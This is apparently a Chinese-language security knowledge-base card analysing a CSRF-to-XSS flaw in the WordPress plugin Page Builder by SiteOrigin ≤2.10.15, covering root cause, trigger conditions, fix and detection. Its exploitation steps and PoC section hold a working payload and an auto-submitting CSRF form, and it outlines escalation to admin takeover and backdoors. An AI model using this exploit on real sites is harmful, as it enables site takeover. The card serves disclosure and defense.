---
id: web-generic-csrf-wordpress-siteorigin-live-editor-panels-data-csrf-xss
title: WordPress Page Builder by SiteOrigin ≤2.10.15 实时编辑器未校验 nonce：CSRF 提交 live_editor_panels_data 渲染小工具内容执行 XSS，可接管管理员
type: scenario
domain: web
path: web/generic/csrf
technique: siteorigin-live-editor-panels-data-csrf-xss
tags:
- web
- csrf
- xss
- wordpress
- plugin
- siteorigin
- live-editor
- no-nonce
- admin-takeover
cve: []
severity: high
confidence: high
affected_versions: Page Builder by SiteOrigin <= 2.10.15
status: verified
created: '2026-11-22'
updated: '2026-12-09'
verification:
  verified_by: verifier-V1010
  verified_at: '2026-12-09T21:57:54+08:00'
  notes: '已对照原文与图08/13/14/18/19/20/21/22/23核对：siteorigin_panels_live_editor=true 判定、post_metadata 挂 get_post_metadata(10,3) 且仅校验 current_user_can(edit_post)+live_editor_post_ID 无 nonce、live_editor_panels_data 的 widget content 直渲染、xss_headers 输出 X-XSS-Protection: 0、Burp CSRF 表单、Firefox 75 环境与 xss 弹窗、修复版 _panelsnonce/wp_verify_nonce(live-editor-preview) 均属实。小问题：卡片把 add_filter(the_content, generate_post_content) 也列入构造函数注册的三个钩子，图13 构造函数仅见 template_redirect/get_post_metadata/wp_enqueue_scripts/show_admin_bar，the_content 过滤器按原文在渲染流程中使用，注册位置未在图中确认。affected_versions 按原文 2.10.15 及以下设置；无 CVE。'
url: /docs/web/generic/csrf/web-generic-csrf-wordpress-siteorigin-live-editor-panels-data-csrf-xss/
draft: false
kb_aliases:
- Page Builder by SiteOrigin CSRF
- SiteOrigin 实时编辑器 XSS
- live_editor_panels_data 注入
- X-XSS-Protection 0
- WordPress 页面构建器 CSRF to XSS
---

## 一句话结论

Page Builder by SiteOrigin ≤ 2.10.15 的前端实时编辑器在 URL 带 `siteorigin_panels_live_editor=true` 时，会把 POST 的 `live_editor_panels_data` JSON 直接渲染成页面内容；该流程只用 `current_user_can('edit_post')` 与 `live_editor_post_ID` 校验身份/目标，没有任何 CSRF nonce，还会主动发送 `X-XSS-Protection: 0` 关闭浏览器 XSS 防护。攻击者生成自动提交表单，诱导已登录管理员访问，即可以站长同源执行 JS（小工具 content 中注入 `<script>`），进而创建管理员账号、安装后门。

## 原理

- **入口判定**（`is_live_editor()`）：`return !empty($_GET['siteorigin_panels_live_editor']);`——请求 URL 只要带该 GET 参数，插件即认为处于实时编辑器模式，并在 `template_redirect` 时挂载相关钩子。
- **实时编辑器类**（`SiteOrigin_Panels_Live_Editor::__construct()`）注册三个关键钩子：
  - `add_action('get_post_metadata', array($this,'post_metadata'), 10, 3)`；
  - `add_action('template_redirect', array($this,'xss_headers'))`；
  - `add_filter('the_content', array($this,'generate_post_content'))`。
- **用请求数据顶替文章内容**（`post_metadata`）：当 `$meta_key == 'panels_data'`、`current_user_can('edit_post', $post_id)`、`!empty($_POST['live_editor_panels_data'])` 且 `$_POST['live_editor_post_ID'] == $post_id` 时，把 `json_decode(wp_unslash($_POST['live_editor_panels_data']), true)` 的结果作为该文章的 `panels_data` 元数据返回——即本次请求渲染用的页面结构完全由 POST 决定，不落库但会被立即渲染。
- **渲染与注入**（`generate_post_content`）：插件通过 `the_content` 过滤器调用 `SiteOrigin_Panels::renderer()->render($post_id, ...)`，把 panels_data 里各小工具（如 Custom HTML）的 `content` 字段直接输出为 HTML。攻击者把 `content` 改成 `<script>...</script>`，脚本即随页面返回并执行。
- **主动关闭浏览器防护**（`xss_headers`）：在 `template_redirect` 阶段，如果 POST 了 `live_editor_panels_data`、当前文章 ID 非空且 `current_user_can('edit_post', $post->ID)`，就 `header('X-XSS-Protection: 0');`，关闭旧版浏览器/IE 的 XSS 审计器，保证注入脚本不被拦截。
- **缺失的 CSRF 防护**：上述校验只证明「当前浏览器持有可编辑该文章的管理员会话」，不证明「请求由站点自身页面发起」。`post_metadata`/`xss_headers` 都没有 `wp_verify_nonce()`/`check_admin_referer()`，因此攻击者可以从第三方页面构造表单跨站提交。
- **为什么能接管管理员**：脚本在 WordPress 站点源下执行，可携带管理员会话调用 `admin-ajax.php`/`wp-admin` 接口创建新管理员、修改选项或上传恶意插件/主题文件；原文即以此链说明可创建管理员账号并安装后门。
- **攻击者需要知道文章 ID**：请求形如 `/?p=<id>&siteorigin_panels_live_editor=true`，且 `live_editor_post_ID` 必须等于该 id；该 id 可从站点公开文章 URL（`?p=`/伪静态映射）获取，管理员能编辑的公开文章通常足够。

## 触发条件

- WordPress 安装 Page Builder by SiteOrigin <= 2.10.15（原文明确「2.10.15及以下」）。
- 受害者管理员已登录 WordPress，且其浏览器会随跨站 POST 发送登录 Cookie（原文在 Firefox 75 下验证；现代浏览器 SameSite=Lax 默认策略可能阻止跨站 POST 携带 Cookie，需旧浏览器或站点将 Cookie 配为 SameSite=None）。
- 攻击者已知一个管理员有权编辑的文章 ID（可由公开页面枚举）。
- 管理员访问攻击者托管的 CSRF HTML 页面（表单一加载即自动提交）。
- 目标页面未配置阻止内联脚本的 CSP（插件自身仅关闭 X-XSS-Protection，不涉及 CSP）。

## 利用步骤

1. 在目标站点找公开文章 ID（如首页文章链接 `?p=177`），确认管理员可编辑该文章。
2. 以管理员身份进入文章编辑页，点击「实时编辑器」，添加一个「自定义 HTML」小工具并保存草稿，抓取 `POST /?p=177&siteorigin_panels_live_editor=true` 请求，记录表单字段 `live_editor_panels_data`（JSON）与 `live_editor_post_ID`。
3. 修改 JSON：把某个 widget 的 `content` 值改为 `<script>alert('xss')</script>`（或接管用 payload）。
4. 用 Burp「Generate CSRF PoC」生成自动提交表单：`action="http://target/?p=177&siteorigin_panels_live_editor=true"`、`method="POST"`，隐藏字段为转义后的 `live_editor_panels_data` 与 `live_editor_post_ID=177`。
5. 把 HTML 放在攻击者服务器/钓鱼页面，诱导管理员打开；浏览器带管理员 Cookie 提交，实时编辑器把 JSON 渲染进响应，脚本执行（原文弹窗 `xss`）。
6. 将 payload 换成创建管理员的请求（`admin-ajax.php`/`user-new.php` 等）或安装后门，完成管理员接管。

## PoC

伪造的实时编辑器数据（POST body，节选；原文将 widget 的 content 改为脚本）：

```text
live_editor_panels_data={"widgets":[{"title":"XSS","content":"<script>alert('xss')</script>","panels_info":{"class":"WP_Widget_Custom_HTML","raw":true,"grid":0,"cell":0,"id":0,"widget_id":"8e68495b-..."}}],"grids":[{"cells":[{"grid":0,"index":0,"weight":1,"style":{}}]}],"grid_cells":[{"grid":0,"index":0,"weight":1,"style":{}}]}&live_editor_post_ID=177
```

CSRF 页面（Burp CSRF PoC generator 生成的结构）：

```html
<form action="http://target/?p=177&siteorigin_panels_live_editor=true" method="POST">
  <input type="hidden" name="live_editor_panels_data"
         value="{&quot;widgets&quot;:[{&quot;title&quot;:&quot;XSS&quot;,&quot;content&quot;:&quot;&lt;script&gt;alert('xss')&lt;/script&gt;&quot;,...}],...}">
  <input type="hidden" name="live_editor_post_ID" value="177">
</form>
<script>document.forms[0].submit();</script>
```

管理员访问页面后，响应中的页面内容包含注入的 `<script>` 并执行；HTTP 响应带 `X-XSS-Protection: 0`。

## 变体与关联

- 变体：可注入字段不限于 Custom HTML 的 `content`，其他会原样输出的 widget 字段（标题、HTML 属性等）同样可能成为注入点。
- 变体：若攻击者已持有可编辑文章的低权限账号，可不经 CSRF 直接打开实时编辑器自触发；CSRF 的意义在于借管理员身份执行。
- 关联：[[web-generic-csrf-phpbb-cve-2019-13376-sid-referer-bbcode-get-csrf-xss]]（同为 CSRF 作为 XSS 投递入口，但依赖 sid 泄露与 GET 传参）；本卡是「缺失 nonce + 请求数据直接渲染」的组合。
- 边界：新版插件在 `xss_headers` 中增加 `if (!isset($_GET['_panelsnonce']) || !wp_verify_nonce($_GET['_panelsnonce'], 'live-editor-preview')) { wp_die(); }` 修复；现代浏览器 SameSite=Lax 默认会拦截跨站 POST 导致会话 Cookie 不随请求发送，实际利用需结合浏览器/站点 Cookie 配置。

## 检测与防御

- 修复：升级 Page Builder by SiteOrigin 至 2.10.16+（xss_headers 增加 `wp_verify_nonce()` 校验）。
- 检测：对 `/?p=*&siteorigin_panels_live_editor=true` 的 POST 请求中出现 `live_editor_panels_data` 且内容含 `<script`、`onerror`、`onload` 等特征；请求 Referer 为站外域名；响应头出现 `X-XSS-Protection: 0`。
- 检测：管理员会话在短时间内新建管理员/安装插件等敏感操作，且来源为异常页面跳转。
- 防御：全站 CSP 限制内联脚本；管理员强制二次确认；WordPress 登录 Cookie 配置 SameSite 策略；插件/主题及时更新。
